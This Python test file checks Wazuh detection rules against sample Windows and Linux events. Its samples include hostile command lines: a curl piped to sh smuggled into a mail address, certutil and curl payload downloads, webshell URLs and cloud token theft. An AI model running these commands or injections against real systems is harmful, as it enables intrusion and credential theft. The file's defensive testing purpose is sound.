"""Regression tests for the Emerging Threats rule patterns.

Checks each rule's <field>, <url>, <match> and <regex> conditions against
Wazuh-style sample values. It can't replace wazuh-logtest, but it catches regex
and escaping mistakes in CI. <url> is checked against the event's "url" key,
<match> and <regex> against "full_log". Every rule in the Emerging Threats
files must have at least one positive and one negative case.

Wazuh's eventchannel decoder keeps Windows path backslashes doubled, so sample
values use '\\\\' (two backslash characters) per separator, like alerts.json.
Every rule's fields must all match (respecting negate) for a positive sample
and at least one must fail for a negative sample.

    python tools/test_emerging_threats.py
"""
import re
import sys
import xml.etree.ElementTree as ET
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
from validate_rules import python_compatible  # noqa: E402

ET_DIR = HERE.parent / "Emerging Threats"
rules = {}
for path in sorted(ET_DIR.glob("*.xml")):
    root = ET.fromstring("<root>" + path.read_text(encoding="utf-8").split("-->", 1)[1] + "</root>")
    rules.update({r.get("id"): r for r in root.iter("rule")})


def W(p):
    """Render a Windows path the way Wazuh stores it (doubled backslashes)."""
    return p.replace("\\", "\\\\")


CONDITION_KEY = {"url": "url", "match": "full_log", "regex": "full_log"}


def matches(rid, event):
    for f in rules[rid]:
        if f.tag == "field":
            name = f.get("name")
        elif f.tag in CONDITION_KEY:
            name = CONDITION_KEY[f.tag]
        else:
            continue
        if name not in event:
            if f.get("negate") == "yes":
                continue
            return False
        pat = f.text.strip()
        if f.get("type") == "pcre2":
            hit = bool(re.search(python_compatible(pat), event[name]))
        elif f.tag == "match":
            hit = pat in event[name]  # OS_Match without anchors is a substring test
        else:
            hit = bool(re.search(pat, event[name]))
        if f.get("negate") == "yes":
            hit = not hit
        if not hit:
            return False
    return True


E = "win.eventdata."
cases = [
    # (rule, expected, event)
    ("150031", True, {E + "image": W(r"C:\Windows\System32\wscript.exe"), E + "currentDirectory": W("E:\\")}),
    ("150031", False, {E + "image": W(r"C:\Windows\System32\wscript.exe"), E + "currentDirectory": W("C:\\")}),
    ("150060", True, {"win.system.eventID": "5145", E + "shareName": W(r"\\*\ADMIN$"), E + "relativeTargetName": "svc.exe"}),
    ("150060", False, {"win.system.eventID": "5145", E + "shareName": W(r"\\*\IPC$"), E + "relativeTargetName": "svc.exe"}),
    ("150011", True, {E + "image": W(r"C:\Users\bob\AppData\Roaming\nsm\client32.exe")}),
    ("150011", False, {E + "image": W(r"C:\Program Files (x86)\NetSupport\NetSupport Manager\client32.exe")}),
    ("150070", True, {E + "targetFilename": W(r"C:\Program Files\Common Files\Microsoft Shared\Web Server Extensions\16\TEMPLATE\LAYOUTS\spinstall0.aspx")}),
    ("150070", False, {E + "targetFilename": W(r"C:\Program Files\Common Files\Microsoft Shared\Web Server Extensions\16\TEMPLATE\LAYOUTS\start.aspx")}),
    ("150071", True, {E + "image": W(r"c:\windows\system32\inetsrv\w3wp.exe"), E + "targetFilename": W(r"C:\Program Files\Common Files\Microsoft Shared\Web Server Extensions\15\TEMPLATE\LAYOUTS\x\shell.aspx")}),
    ("150071", False, {E + "image": W(r"C:\Program Files\Microsoft Office Servers\16.0\Bin\psconfig.exe"), E + "targetFilename": W(r"C:\Program Files\Common Files\Microsoft Shared\Web Server Extensions\16\TEMPLATE\LAYOUTS\a.aspx")}),
    ("150072", True, {E + "parentImage": W(r"c:\windows\system32\inetsrv\w3wp.exe"), E + "image": W(r"C:\Windows\System32\cmd.exe"), E + "commandLine": "cmd /c whoami"}),
    ("150072", True, {E + "parentImage": W(r"C:\apache-tomcat-9.0\bin\java.exe"), E + "image": W(r"C:\Windows\System32\nltest.exe"), E + "commandLine": "nltest /dclist:"}),
    ("150072", False, {E + "parentImage": W(r"C:\Program Files\Java\bin\java.exe"), E + "image": W(r"C:\Windows\System32\cmd.exe"), E + "commandLine": "cmd /c build"}),
    ("150072", False, {E + "parentImage": W(r"C:\ManageEngine\jre\bin\tomcat\java.exe"), E + "image": W(r"C:\Windows\System32\sc.exe"), E + "commandLine": W(r"sc query ADManager Plus")}),
    ("150073", True, {E + "parentImage": W(r"C:\Program Files (x86)\ScreenConnect\ScreenConnect.Service.exe"), E + "image": W(r"C:\Windows\System32\cmd.exe")}),
    ("150073", False, {E + "parentImage": W(r"C:\Program Files (x86)\ScreenConnect Client (abc)\ScreenConnect.ClientService.exe"), E + "image": W(r"C:\Windows\System32\cmd.exe")}),
    ("150074", True, {E + "parentImage": W(r"C:\Program Files\PaperCut MF\server\bin\win\pc-app.exe"), E + "image": W(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe")}),
    ("150075", True, {E + "parentImage": W(r"C:\Program Files\Update Services\Services\WsusService.exe"), E + "image": W(r"C:\Windows\System32\cmd.exe")}),
    ("150076", True, {E + "parentCommandLine": W(r'c:\windows\system32\inetsrv\w3wp.exe -ap "WsusPool" -v "v4.0"'), E + "image": W(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe")}),
    ("150076", False, {E + "parentCommandLine": W(r'c:\windows\system32\inetsrv\w3wp.exe -ap "DefaultAppPool"'), E + "image": W(r"C:\Windows\System32\cmd.exe")}),
    ("150080", True, {"win.system.eventID": "4886", E + "attributes": "cdc:dc01.corp.local\nrmd:ws22.corp.local"}),
    ("150080", False, {"win.system.eventID": "4886", E + "attributes": "CertificateTemplate:User"}),
    ("150081", True, {"win.system.eventID": "4887", E + "attributes": "rmd:ghost01.corp.local"}),
    ("150082", True, {"win.system.eventID": "4741", E + "targetUserName": "GHOST-7F2A$"}),
    ("150082", False, {"win.system.eventID": "4741", E + "targetUserName": "WS-0042$"}),
    ("150083", True, {E + "targetFilename": W(r"C:\Windows\Temp\RS-{1B2C3D4E-0000}\TieringEngineService.exe")}),
    ("150083", False, {E + "targetFilename": W(r"C:\Windows\System32\TieringEngineService.exe")}),
    ("150084", True, {E + "pipeName": W(r"\REDSUN")}),
    ("150084", False, {E + "pipeName": W(r"\REDSUNSET")}),
    ("150085", True, {E + "parentImage": W(r"C:\Windows\Temp\RS-{x}\TieringEngineService.exe"), E + "image": W(r"C:\Windows\System32\conhost.exe"), E + "user": W(r"NT AUTHORITY\SYSTEM")}),
    ("150086", True, {E + "image": W(r"C:\Program Files\WindowsApps\Microsoft.ScreenSketch\SnippingTool\SnippingTool.exe"), E + "commandLine": W(r'"SnippingTool.exe" ms-screensketch:edit?&filePath=\\10.0.0.5\share\a.png')}),
    ("150086", True, {E + "image": W(r"C:\x\SnippingTool.exe"), E + "commandLine": "SnippingTool.exe ms-screensketch:edit?&filePath=%5C%5Cevil%5Cx"}),
    ("150086", False, {E + "image": W(r"C:\x\SnippingTool.exe"), E + "commandLine": W(r"SnippingTool.exe ms-screensketch:edit?&filePath=C:\Users\a\b.png")}),
    ("150087", True, {"win.system.message": "Faulting application name: lsass.exe, version: 10.0.20348.1\r\nFaulting module name: netlogon.dll, version: 10.0\r\nException code: 0xc0000409"}),
    ("150087", False, {"win.system.message": "Faulting application name: chrome.exe\r\nFaulting module name: netlogon.dll\r\nException code: 0xc0000409"}),
    ("150090", True, {E + "commandLine": W(r'cmd.exe /c cscript "C:\Users\a\AppData\Local\Temp\6202033.vbs" //nologo && del "C:\Users\a\AppData\Local\Temp\6202033.vbs"')}),
    ("150090", True, {E + "commandLine": "curl.exe -s http://sfrclak.com:8000/6202033"}),
    ("150090", True, {E + "commandLine": W(r'"C:\ProgramData\wt.exe" -w hidden -ep bypass -file C:\x.ps1')}),
    ("150091", True, {E + "image": W(r"C:\Program Files\nodejs\node.exe"), E + "targetFilename": W(r"C:\ProgramData\wt.exe")}),
    ("150091", True, {E + "image": W(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"), E + "targetFilename": W(r"C:\Users\a\AppData\Local\Temp\6202033.ps1")}),
    ("150091", False, {E + "image": W(r"C:\Program Files\nodejs\node.exe"), E + "targetFilename": W(r"C:\ProgramData\other.exe")}),
    ("150092", True, {E + "queryName": "git-tanstack.com"}),
    ("150092", False, {E + "queryName": "www.tanstack.com"}),
    ("150093", True, {E + "queryName": "filev2.getsession.org", E + "image": W(r"C:\Program Files\nodejs\node.exe")}),
    ("150093", False, {E + "queryName": "filev2.getsession.org", E + "image": W(r"C:\Users\a\AppData\Local\Programs\Session\Session.exe")}),
    ("150094", True, {E + "targetFilename": W(r"C:\Users\a\.claude\router_runtime.js")}),
    ("150094", True, {E + "targetFilename": W(r"C:\src\app\node_modules\x\tanstack_runner.js")}),
    ("150094", False, {E + "targetFilename": W(r"C:\src\app\router.js")}),
    ("150095", True, {E + "image": W(r"C:\Users\a\.bun\bin\bun.exe"), E + "commandLine": "bun run tanstack_runner.js"}),
]

L = "eventdata."  # Sysmon for Linux
cases += [
    ("152000", True, {E + "parentImage": W(r"C:\Program Files (x86)\ScreenConnect Client (1a2b)\ScreenConnect.WindowsClient.exe"), E + "parentCommandLine": '"ScreenConnect.WindowsClient.exe" "RunFile" "x"', E + "image": W(r"C:\Windows\System32\cmd.exe"), E + "commandLine": W(r'cmd.exe /c "C:\Windows\Temp\ScreenConnect\26.1\update_1a2b3c4d.bat"')}),
    ("152000", False, {E + "parentImage": W(r"C:\Program Files (x86)\ScreenConnect Client (1a2b)\ScreenConnect.WindowsClient.exe"), E + "parentCommandLine": "ScreenConnect.WindowsClient.exe", E + "image": W(r"C:\Windows\System32\cmd.exe"), E + "commandLine": "cmd.exe /c ipconfig"}),
    ("152001", True, {E + "commandLine": W(r'msiexec.exe /a "C:\Users\a\AppData\Local\Temp\wupdate_1a2b3c4d.msi" /qn TARGETDIR=C:\Users\a\AppData\Local\wclient_1a2b3c4d')}),
    ("152001", False, {E + "commandLine": W(r'msiexec.exe /i "C:\Temp\ScreenConnect.ClientSetup.msi" /qn')}),
    ("152002", True, {E + "image": W(r"C:\Users\a\AppData\Local\wclient_1a2b3c4d\ScreenConnect\WindowsUpdate.WindowsClient.exe")}),
    ("152002", False, {E + "image": W(r"C:\Program Files (x86)\ScreenConnect Client (1a2b)\ScreenConnect.WindowsClient.exe")}),
    ("152003", True, {E + "queryName": "relay.masterdarky.com"}),
    ("152003", False, {E + "queryName": "masterdarky.com.example.org"}),
    ("152005", True, {E + "parentImage": W(r"C:\Program Files\AhsayCBS\bin\cbssvcX64.exe"), E + "image": W(r"C:\Windows\System32\curl.exe")}),
    ("152005", False, {E + "parentImage": W(r"C:\Program Files\AhsayCBS\bin\cbssvcX64.exe"), E + "image": W(r"C:\Program Files\AhsayCBS\java\bin\java.exe")}),
    ("152006", True, {E + "commandLine": "certutil -urlcache -f http://x/WinRing0x64.sys C:\\ProgramData\\WinRing0x64.sys"}),
    ("152006", False, {E + "commandLine": "certutil -urlcache -f http://x/driver.sys"}),
    ("152010", True, {E + "image": W(r"C:\Users\dev\AppData\Local\Temp\bun-dl-8f3a\bun-windows-x64\bun.exe")}),
    ("152010", False, {E + "image": W(r"C:\Users\dev\.bun\bin\bun.exe")}),
    ("152011", True, {L + "image": "/tmp/bun-dl-8f3a/bun-linux-x64/bun"}),
    ("152011", False, {L + "image": "/home/dev/.bun/bin/bun"}),
    ("152012", True, {E + "parentImage": W(r"C:\Users\dev\AppData\Local\Temp\bun-dl-1\bun.exe"), E + "commandLine": "gh auth token"}),
    ("152012", False, {E + "parentImage": W(r"C:\Users\dev\AppData\Local\Temp\bun-dl-1\bun.exe"), E + "commandLine": "gh pr list"}),
    ("152013", True, {L + "parentImage": "/tmp/bun-dl-1/bun", L + "commandLine": "az account get-access-token --output json"}),
    ("152013", False, {L + "parentImage": "/usr/bin/bash", L + "commandLine": "az account get-access-token"}),
    ("152014", True, {E + "targetFilename": W(r"C:\src\app\.vscode\setup.mjs")}),
    ("152014", True, {E + "targetFilename": W(r"C:\Users\dev\AppData\Local\Temp\math_0f8fad5b-d9cb-469f-a165-70867728950e.js")}),
    ("152014", False, {E + "targetFilename": W(r"C:\src\app\scripts\setup.mjs")}),
    ("152015", True, {L + "targetFilename": "/home/dev/src/app/.claude/setup.mjs"}),
    ("152015", False, {L + "targetFilename": "/home/dev/src/app/setup.mjs"}),
    ("152016", True, {E + "queryName": "api.npm-cache.com"}),
    ("152016", False, {E + "queryName": "registry.npmjs.org"}),
    ("152020", True, {E + "targetFilename": W(r"C:\Python312\Lib\site-packages\cook.pth")}),
    ("152020", False, {E + "targetFilename": W(r"C:\Python312\Lib\site-packages\distutils-precedence.pth")}),
    ("152021", True, {L + "targetFilename": "/tmp/.pc_once_72129118c59f5636c0bb"}),
    ("152021", True, {L + "targetFilename": "/usr/lib/python3/dist-packages/../site-packages/cook.pth"}),
    ("152021", False, {L + "targetFilename": "/usr/lib/python3.12/site-packages/cookiecutter.pth"}),
    ("152022", True, {E + "queryName": "www.litellm.dev"}),
    ("152022", False, {E + "queryName": "docs.litellm.ai"}),
    ("152023", True, {L + "targetFilename": "/home/ci/.config/systemd/user/sysmon.service"}),
    ("152023", False, {L + "targetFilename": "/etc/systemd/system/sysmon.service"}),
    ("152024", True, {L + "commandLine": "tar -czf /tmp/tpcp.tar.gz payload.enc session.key.enc"}),
    ("152024", False, {L + "commandLine": "tar -czf /tmp/backup.tar.gz /etc"}),
    ("152030", True, {E + "commandLine": "lynx.exe --file C:\\data --mode fast --noprint"}),
    ("152030", False, {E + "commandLine": "lynx.exe --mode fast"}),
    ("152031", True, {E + "image": W(r"C:\Users\a\Downloads\GoldenDMSA.exe")}),
    ("152031", False, {E + "image": W(r"C:\Windows\System32\dsa.exe")}),
    ("152032", True, {E + "commandLine": "x.exe bruteforce -s S-1-5-21-111-222-333 -d corp.local -k 0011aabb"}),
    ("152032", False, {E + "commandLine": "x.exe -s S-1-5-21-111-222-333 -d corp.local -k 0011aabb"}),
    ("152033", True, {E + "image": W(r"C:\Windows\System32\SystemSettingsAdminFlows.exe"), E + "commandLine": "SystemSettingsAdminFlows.exe Defender RTP 1"}),
    ("152033", True, {E + "image": W(r"C:\Windows\System32\SystemSettingsAdminFlows.exe"), E + "commandLine": "SystemSettingsAdminFlows.exe Defender SubmitSamplesConsent 0"}),
    ("152033", False, {E + "image": W(r"C:\Windows\System32\SystemSettingsAdminFlows.exe"), E + "commandLine": "SystemSettingsAdminFlows.exe SetInternetTime 1"}),
    ("152034", True, {E + "image": W(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"), E + "commandLine": "powershell -c \"$c=[ADSI]('WinNT://PC'); $u=$c.Create('User','x'); $u.SetInfo()\""}),
    ("152034", False, {E + "image": W(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"), E + "commandLine": "powershell -c \"[ADSI]'LDAP://CN=Users,DC=corp'\""}),
    ("152035", True, {E + "imageLoaded": W(r"C:\Users\a\Desktop\offreg.dll"), E + "image": W(r"C:\Users\a\Desktop\tool.exe")}),
    ("152035", False, {E + "imageLoaded": W(r"C:\Windows\System32\offreg.dll"), E + "image": W(r"C:\Windows\System32\dism.exe")}),
    ("152036", True, {E + "targetFilename": W(r"C:\Users\Public\Downloads\NTUSER.DAT")}),
    ("152036", False, {E + "targetFilename": W(r"C:\Users\bob\NTUSER.DAT")}),
    ("152036", False, {E + "targetFilename": W(r"C:\Users\bob\AppData\Local\Microsoft\Windows\UsrClass.dat")}),
    ("152037", True, {E + "queryName": "10.0.0.5.nip.io"}),
    ("152037", False, {E + "queryName": "nip.io.example.com"}),
    ("152040", True, {L + "image": "/usr/bin/kmod", L + "commandLine": "/sbin/modprobe -q -- crypto-authencesn(hmac(sha256),cbc(aes))"}),
    ("152040", False, {L + "image": "/usr/sbin/modprobe", L + "commandLine": "modprobe nf_tables"}),
    ("152050", True, {"url": "/wp-content/plugins/wp2shell_a1b2/shell.php?cmd=id"}),
    ("152050", False, {"url": "/wp-content/plugins/wp2shell_a1b2/readme.txt"}),
    ("152051", True, {"full_log": '203.0.113.9 - - [04/Dec/2026:10:00:00 +0000] "POST /wp-json/batch/v1 HTTP/1.1" 207 512 "-" "wp2shell"'}),
    ("152051", False, {"full_log": '203.0.113.9 - - [04/Dec/2026:10:00:00 +0000] "GET / HTTP/1.1" 200 512 "-" "Mozilla/5.0"'}),
    ("152052", True, {"full_log": '198.51.100.7 - - [04/Dec/2026:10:00:00 +0000] "GET /cgi-bin/x HTTP/1.1" 404 0 "-" "libredtail-http"'}),
    ("152052", False, {"full_log": '198.51.100.7 - - [04/Dec/2026:10:00:00 +0000] "GET / HTTP/1.1" 200 0 "-" "curl/8.5"'}),
    ("152053", True, {"url": "/hax.jspws?cmd=whoami"}),
    ("152053", False, {"url": "/app/rest/server"}),
    ("152055", True, {"full_log": "postfix/smtpd[123]: warning: Illegal address syntax from unknown[203.0.113.5] in RCPT command: <x$(curl http://x/a|sh)@corp.local>"}),
    ("152055", False, {"full_log": "postfix/smtpd[123]: warning: Illegal address syntax from unknown[203.0.113.5] in RCPT command: <bad address@corp.local>"}),
    ("152056", True, {L + "parentCommandLine": "/bin/sh -c /opt/zimbra/data/tmp/.swatchdog_script", L + "commandLine": "snmptrap -v2c ZIMBRA-MIB::zmServiceName s 'mta;id' ZIMBRA-MIB::zmServiceStatus i 1"}),
    ("152056", False, {L + "parentCommandLine": "/bin/sh -c /opt/zimbra/data/tmp/.swatchdog_script", L + "commandLine": "snmptrap -v2c ZIMBRA-MIB::zmServiceName s 'mta' ZIMBRA-MIB::zmServiceStatus i 1"}),
    ("152060", True, {E + "image": W(r"C:\PerfLogs\procdump64.exe")}),
    ("152060", False, {E + "image": W(r"C:\Tools\Sysinternals\procdump64.exe")}),
    ("152061", True, {E + "image": W(r"C:\ProgramData\HideUL_x64.exe")}),
    ("152061", False, {E + "image": W(r"C:\ProgramData\Hide.exe")}),
    ("152062", True, {E + "targetFilename": W(r"D:\Shares\Finance\q3.xlsx.locked_wip")}),
    ("152062", False, {E + "targetFilename": W(r"D:\Shares\Finance\q3.xlsx.locked")}),
]

# Every rule added from the H2 2026 file on needs a positive and a negative case.
covered = {(rid, expected) for rid, expected, _ in cases}
missing = [rid for rid in rules if int(rid) >= 152000 and not {(rid, True), (rid, False)} <= covered]

failed = 0
for rid, expected, event in cases:
    got = matches(rid, event)
    if got != expected:
        failed += 1
        print(f"FAIL {rid}: expected {expected}, got {got} for {event}")
for rid in missing:
    failed += 1
    print(f"FAIL {rid}: needs at least one positive and one negative case")
print(f"{len(cases) - failed}/{len(cases)} cases passed")
sys.exit(1 if failed else 0)
